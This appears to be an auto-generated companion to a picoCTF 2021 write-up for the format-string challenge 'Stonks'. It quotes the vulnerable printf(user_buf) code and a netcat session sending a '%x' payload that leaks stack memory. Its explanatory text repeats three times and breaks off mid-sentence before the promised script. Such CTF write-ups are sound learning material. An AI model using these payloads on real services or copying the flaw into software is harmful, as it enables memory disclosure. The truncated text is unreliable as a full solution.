# Stonks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-99141C3B7A2E265E`
> Repository: Dvd848/CTFs
> Original path: 2021_picoCTF/Stonks.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF/Stonks.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** picoCTF
**Difficulty:** 

## Description

I decided to try something noone else has before. I made a bot to automatically trade stonks for me using AI and machine learning. I wouldn't believe you if you told me it's unsecure!

## Concept

I decided to try something noone else has before. I made a bot to automatically trade stonks for me using AI and machine learning. I wouldn't believe you if you told me it's unsecure!

## Objective

Reproduce the documented solution for Stonks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python, pwntools, file

## Phases

### exploitation: Solution

Let's connect to the attached service: We can see from the source code that if we choose to buy stonks, we are able to enter a string which is used as the format string for printf. This is vulnerable to a format string attack. Let's print some variables from the stack using this vulnerability: Variables from the stack were leaked as the token. After some leaking and decoding, we can find out that the flag starts at the 15th DWORD from our leak base. We can automate the leak using the following s

```bash
┌──(user@kali)-[/media/sf_CTFs/pico/Stonks]
└─$ nc mercury.picoctf.net 16439
Welcome back to the trading app!

What would you like to do?
1) Buy some stonks!
2) View my portfolio
```

### exploitation: Solution (command 2)

Let's connect to the attached service: We can see from the source code that if we choose to buy stonks, we are able to enter a string which is used as the format string for printf. This is vulnerable to a format string attack. Let's print some variables from the stack using this vulnerability: Variables from the stack were leaked as the token. After some leaking and decoding, we can find out that the flag starts at the 15th DWORD from our leak base. We can automate the leak using the following s

```c
printf("What is your API token?\n");
scanf("%300s", user_buf);
printf("Buying stonks with token:\n");
printf(user_buf);
```

### exploitation: Solution (command 3)

Let's connect to the attached service: We can see from the source code that if we choose to buy stonks, we are able to enter a string which is used as the format string for printf. This is vulnerable to a format string attack. Let's print some variables from the stack using this vulnerability: Variables from the stack were leaked as the token. After some leaking and decoding, we can find out that the flag starts at the 15th DWORD from our leak base. We can automate the leak using the following s

```bash
┌──(user@kali)-[/media/sf_CTFs/pico/Stonks]
└─$ nc mercury.picoctf.net 16439
Welcome back to the trading app!

What would you like to do?
1) Buy some stonks!
2) View my portfolio
1
Using patented AI algorithms to buy stonks
Stonks chosen
What is your API token?
%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.
Buying stonks with token:
<REDACTED_SECRET>
Portfolio as of Mon Apr  5 19:16:34 UTC 2021

2 shares of VVHA
1 shares of SCN
22 shares of IHMA
57 shares of RES
178 shares of KLMW
111 shares of MAG
400 shares of VGGF
416 shares of SYKP
Goodbye!
```

## Source

- Repository: `Dvd848/CTFs`
- Path: `2021_picoCTF/Stonks.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2021_picoCTF/Stonks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
